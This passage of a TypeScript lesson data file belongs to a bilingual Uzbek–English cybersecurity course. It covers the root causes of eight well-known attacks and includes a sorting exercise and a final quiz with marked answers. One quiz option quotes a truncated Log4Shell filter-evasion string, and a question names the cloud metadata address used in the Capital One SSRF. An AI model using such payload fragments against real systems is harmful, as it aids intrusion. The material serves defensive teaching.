            "PowerShell skriptida PAM admin paroli ochiq yozilgan",
            "A PowerShell script holds the PAM admin password in plain text",
          ),
          options: [
            t("Skript nomini o‘zgartirish", "Rename the script"),
            t(
              "Skriptni boshqa papkaga ko‘chirish",
              "Move the script to another folder",
            ),
            t(
              "Sirlarni skanerlash va parollarni kod o‘rniga seyfdan vaqtincha olish",
              "Scan for secrets and fetch passwords from a vault at run time instead of code",
            ),
          ],
          answer: 2,
          why: t(
            "Parol skriptda bo‘lmasa, uni papkadan o‘qib bo‘lmaydi. Nomini o‘zgartirish yoki ko‘chirish faqat qidiruvni biroz qiyinlashtiradi.",
            "If the password isn’t in the script, nobody can read it from the folder. Renaming or moving only makes searching slightly harder.",
          ),
        },
        {
          step: t(
            "Bitta PAM admin hisobi — hamma narsaga kalit",
            "One PAM admin account is the key to everything",
          ),
          options: [
            t(
              "PAM adminligi uchun alohida kuchli MFA, sessiyalarni tasdiqlash va ommaviy eksportga ogohlantirish",
              "Separate strong MFA for PAM admins, approved sessions and alerts on bulk export",
            ),
            t("Parollarni Excel’da saqlash", "Keep passwords in Excel"),
            t(
              "Hamma xodimga PAM admin huquqini berish",
              "Give every employee PAM admin rights",
            ),
          ],
          answer: 0,
          why: t(
            "Eng qimmatli hisob eng kuchli himoyaga muhtoj: parolning o‘zi yetmasligi kerak, ommaviy sirlarni yuklash esa darhol signal berishi kerak.",
            "The most valuable account needs the strongest protection: a password alone must not be enough, and a bulk secret export must raise an alarm.",
          ),
        },
      ],
    },
  },

  // --- Summary -----------------------------------------------------------------
  {
    id: 18,
    group: SUMMARY,
    title: t("Ildiz sabablar", "Root causes"),
    minutes: 6,
    intro: t(
      "Sakkiz hujum — sakkiz xil hikoya. Lekin ularning ildiz sabablari bir necha toifaga to‘planadi. Himoyani rejalashtirishda aynan shu toifalar muhim.",
      "Eight attacks, eight stories. But their root causes fall into a handful of categories — and those categories are what defence planning is built on.",
    ),
    analogy: t(
      "Shifokor yuzlab bemorni ko‘rsa ham, kasalliklarning ko‘pi bir necha sababdan kelishini biladi: gigiyena, ovqat, harakat. Kiberxavfsizlikda ham shunday.",
      "A doctor sees hundreds of patients but knows most illness comes from a few causes: hygiene, diet, exercise. Cybersecurity is the same.",
    ),
    theory: [
      t(
        "Eng ko‘p uchraydigan sabablar: yamalmagan zaifliklar, zaif yoki o‘g‘irlangan parollar (MFA yo‘q), noto‘g‘ri sozlamalar va ortiqcha huquqlar, ishonilgan yetkazib beruvchi orqali hujum va odamlarni aldash.",
        "The most common causes: unpatched flaws, weak or stolen passwords (no MFA), misconfiguration and excessive rights, attacks through a trusted supplier, and deceiving people.",
      ),
      t(
        "Diqqat qiling: sakkiz hujumdan birortasida ham “sehrli” yangi texnologiya hal qiluvchi bo‘lmagan. Ko‘pchiligini oddiy “kiber gigiyena” to‘xtatgan bo‘lardi: yamoq, MFA, eng kam huquq, segmentatsiya, zaxira va monitoring.",
        "Notice: none of the eight hinged on some “magic” new technology. Plain cyber hygiene would have stopped most of them: patching, MFA, least privilege, segmentation, backups and monitoring.",
      ),
    ],
    task: t(
      "Har bir hujumni uning asosiy ildiz sababi bo‘yicha toifalang.",
      "Sort each attack by its main root cause.",
    ),
    hint: t(
      "Equifax, WannaCry va Log4Shell — tuzatishi chiqqan zaifliklar. Mirai va Colonial — parol. Capital One — sozlama va huquq. SolarWinds — yetkazib beruvchi. Uber — odam.",
      "Equifax, WannaCry and Log4Shell — flaws with fixes available. Mirai and Colonial — passwords. Capital One — configuration and rights. SolarWinds — the supplier. Uber — a person.",
    ),
    widget: {
      type: "sort",
      buckets: [
        { id: "patch", label: t("Yamalmagan zaiflik", "Unpatched flaw") },
        {
          id: "password",
          label: t(
            "Zaif/o‘g‘irlangan parol, MFA yo‘q",
            "Weak/stolen password, no MFA",
          ),
        },
        {
          id: "config",
          label: t(
            "Noto‘g‘ri sozlama va keng huquq",
            "Misconfiguration and broad rights",
          ),
        },
        { id: "supply", label: t("Ta’minot zanjiri", "Supply chain") },
        {
          id: "people",
          label: t("Ijtimoiy muhandislik", "Social engineering"),
        },
      ],
      items: [
        {
          label: t("Mirai: zavod parollari", "Mirai: factory passwords"),
          bucket: "password",
        },
        {
          label: t("Equifax: Apache Struts", "Equifax: Apache Struts"),
          bucket: "patch",
        },
        {
          label: t("WannaCry: MS17-010", "WannaCry: MS17-010"),
          bucket: "patch",
        },
        {
          label: t(
            "Capital One: SSRF + IAM roli",
            "Capital One: SSRF + IAM role",
          ),
          bucket: "config",
        },
        {
          label: t(
            "SolarWinds: Orion yangilanishi",
            "SolarWinds: the Orion update",
          ),
          bucket: "supply",
        },
        {
          label: t("Colonial: eski VPN hisobi", "Colonial: an old VPN account"),
          bucket: "password",
        },
        {
          label: t(
            "Log4Shell: eski Log4j kutubxonasi",
            "Log4Shell: an old Log4j library",
          ),
          bucket: "patch",
        },
        {
          label: t(
            "Uber: WhatsApp’dagi “IT xodim”",
            "Uber: “IT support” on WhatsApp",
          ),
          bucket: "people",
        },
      ],
    },
  },
  {
    id: 19,
    group: SUMMARY,
    title: t("Yakuniy sinov", "Final test"),
    minutes: 8,
    intro: t(
      "Kursning yakuniy sinovi: haqiqiy hujumlar asosidagi vaziyatlar. Har bir savolda hujumchi yoki himoyachi o‘rnida qaror qabul qiling.",
      "The course’s final test: situations drawn from real attacks. In each question decide as the attacker or the defender.",
    ),
    analogy: t(
      "Uchuvchilar simulyatorda halokatlarni qayta o‘ynab o‘rganadi — haqiqiy parvozda esa to‘g‘ri qaror avtomatik keladi.",
      "Pilots learn by replaying crashes in a simulator — so in a real flight the right decision comes automatically.",
    ),
    theory: [
      t(
        "Savollar kursdagi barcha sakkiz hujumni qamraydi. Har bir to‘g‘ri javobdan keyin qisqa izoh chiqadi.",
        "The questions cover all eight attacks. A short explanation follows every right answer.",
      ),
    ],
    task: t(
      "Barcha 8 savolga to‘g‘ri javob bering.",
      "Answer all 8 questions correctly.",
    ),
    hint: t(
      "Har bir savolda so‘rang: bu hujum zanjirining qaysi bo‘g‘ini va uni aynan nima to‘xtatadi?",
      "For each question ask: which link of the chain is this, and what exactly stops it?",
    ),
    widget: {
      type: "quiz",
      questions: [
        {
          ask: t(
            "Kompaniyangiz yangi IP-kameralar o‘rnatdi. Mirai kabi botnetdan himoyalanish uchun birinchi navbatda nima qilinadi?",
            "Your company installed new IP cameras. What comes first to protect them from a Mirai-style botnet?",
          ),
          options: [
            t(
              "Zavod parolini o‘zgartirish va Telnet’ni o‘chirish",
              "Change the factory password and turn Telnet off",
            ),
            t(
              "Kameralarga antivirus o‘rnatish",
              "Install antivirus on the cameras",
            ),
            t(
              "Kameralarni ko‘proq yorug‘likka joylash",
              "Place the cameras in brighter light",
            ),
          ],
          answer: 0,
          explain: t(
            "Mirai faqat zavod parollari va ochiq Telnet’dan foydalangan.",
            "Mirai used nothing but factory passwords and open Telnet.",
          ),
        },
        {
          ask: t(
            "Equifax o‘g‘irligi nima uchun 76 kun sezilmadi?",
            "Why did the Equifax theft go unnoticed for 76 days?",
          ),
          options: [
            t(
              "Hujumchilar juda tez ishlagan",
              "The attackers worked very fast",
            ),
            t(
              "Trafikni tekshiruvchi qurilmaning sertifikati eskirgan va u shifrlangan trafikni ko‘rmagan",
              "The inspection device’s certificate had expired, so it couldn’t see encrypted traffic",
            ),
            t("Equifax’da internet yo‘q edi", "Equifax had no internet"),
          ],
          answer: 1,
          explain: t(
            "Sertifikat yangilangan kuni shubhali trafik darhol ko‘rindi.",
            "The day the certificate was renewed, the suspicious traffic showed up at once.",
          ),
        },
        {
          ask: t(
            "WannaCry kasalxona ichida nima uchun bunchalik tez tarqaldi?",
            "Why did WannaCry spread so fast inside hospitals?",
          ),
          options: [
            t("Xodimlar ko‘p havolani bosgan", "Staff clicked many links"),
            t("Kompyuterlar parolsiz edi", "The computers had no passwords"),
            t(
              "Ichki tarmoq bo‘linmagan, 445-port ochiq va mart yamog‘i o‘rnatilmagan edi",
              "The internal network was flat, port 445 open and the March patch missing",
            ),
          ],
          answer: 2,
          explain: t(
            "Qurt foydalanuvchini kutmagan: ochiq SMB va yamalmagan Windows yetarli edi.",
            "The worm waited for no user: open SMB and unpatched Windows were enough.",
          ),
        },
        {
          ask: t(
            "Capital One hujumida 169.254.169.254 manziliga so‘rovni kim yuborgan?",
            "In the Capital One attack, who sent the request to 169.254.169.254?",
          ),
          options: [
            t(
              "Bankning o‘z WAF serveri — hujumchi buyrug‘i bilan (SSRF)",
              "The bank’s own WAF server — on the attacker’s behalf (SSRF)",
            ),
            t(
              "Hujumchining noutbuki to‘g‘ridan to‘g‘ri",
              "The attacker’s laptop directly",
            ),
            t("Bank mijozlari", "Bank customers"),
          ],
          answer: 0,
          explain: t(
            "Metadata manzili faqat bulut ichidan ko‘rinadi — shuning uchun server o‘zi so‘rashga majbur qilingan. IMDSv2 bunday oddiy SSRF’ni to‘sadi.",
            "The metadata address is only reachable from inside the cloud, so the server itself was made to ask. IMDSv2 blocks this kind of simple SSRF.",
          ),
        },
        {
          ask: t(
            "SolarWinds yangilanishi raqamli imzoga ega edi. Bu nimani anglatadi?",
            "The SolarWinds update carried a valid digital signature. What does that mean?",
          ),
          options: [
            t(
              "Dastur xavfsiz ekani kafolatlangan",
              "The program is guaranteed safe",
            ),
            t(
              "Dastur SolarWinds’dan kelgan va yo‘lda o‘zgarmagan — lekin zarar imzodan oldin qo‘shilgan",
              "It came from SolarWinds and wasn’t changed in transit — but the harm was added before signing",
            ),
            t("Imzo soxta bo‘lgan", "The signature was forged"),
          ],
          answer: 1,
          explain: t(
            "Imzo manbani va yaxlitlikni isbotlaydi, xavfsizlikni emas. Shuning uchun build muhitining o‘zini himoyalash kerak.",
            "A signature proves origin and integrity, not safety. That’s why the build environment itself needs protecting.",
          ),
        },
        {
          ask: t(
            "Colonial Pipeline hujumini eng arzon va eng ishonchli to‘xtatishi mumkin bo‘lgan bitta chora qaysi?",
            "Which single control would most cheaply and reliably have stopped the Colonial Pipeline attack?",
          ),
          options: [
            t("Quvurni yangilash", "Replace the pipeline"),
            t("Bitkoinni taqiqlash", "Ban bitcoin"),
            t(
              "VPN’da MFA’ni majburiy qilish (va eski hisoblarni o‘chirish)",
              "Mandatory MFA on the VPN (and removing old accounts)",
            ),
          ],
          answer: 2,
          explain: t(
            "Hujum sizib chiqqan parol bilan MFA’siz hisobdan boshlangan; ikkinchi omil uni boshidayoq to‘xtatardi.",
            "It began with a leaked password on an account without MFA; a second factor would have stopped it at the start.",
          ),
        },
        {
          ask: t(
            "WAF “${jndi:” matnini to‘sadi. Log4Shell’dan himoyalanish uchun bu yetarlimi?",
            "Your WAF blocks the text “${jndi:”. Is that enough against Log4Shell?",
          ),
          options: [
            t(
              "Yo‘q — ${${lower:j}ndi:…} kabi niqoblashlar o‘tadi; Log4j’ni yangilash va tashqi ulanishlarni cheklash kerak",
              "No — disguises like ${${lower:j}ndi:…} get through; upgrade Log4j and restrict outbound connections",
            ),
            t("Ha, to‘liq yetarli", "Yes, completely"),
            t("Ha, agar sayt HTTPS bo‘lsa", "Yes, if the site uses HTTPS"),
          ],
          answer: 0,
          explain: t(
            "Filtr — vaqtinchalik chora. Ildiz tuzatish — zaif kutubxonani yangilash.",
            "A filter is a stopgap. The root fix is upgrading the vulnerable library.",
          ),
        },
        {
          ask: t(
            "Telefoningizga ketma-ket 20 ta MFA so‘rovi keldi, keyin “IT xizmati” yozib “tasdiqlang, to‘xtaydi” dedi. Nima qilasiz?",
            "Your phone gets 20 MFA prompts in a row, then “IT support” messages: “approve it and they’ll stop”. What do you do?",
          ),
          options: [
            t("Tasdiqlayman, shovqin to‘xtasin", "Approve, to stop the noise"),
            t(
              "Rad etaman, parolimni almashtiraman va xavfsizlik jamoasiga xabar beraman",
              "Deny, change my password and report to the security team",
            ),
            t(
              "Telefonni o‘chirib, ertaga qarayman",
              "Switch the phone off and check tomorrow",
            ),
          ],
          answer: 1,
          explain: t(
            "Kutilmagan MFA so‘rovlari parolingiz allaqachon o‘g‘irlanganini bildiradi. Uber’da aynan “ha” bosilgani hujumni ochib berdi.",
            "Unexpected MFA prompts mean your password is already stolen. At Uber, that one approval opened the door.",
          ),
        },
      ],
    },
  },
];

export const restoreProgress = (raw: unknown) => restoreLessons(raw, LESSONS);
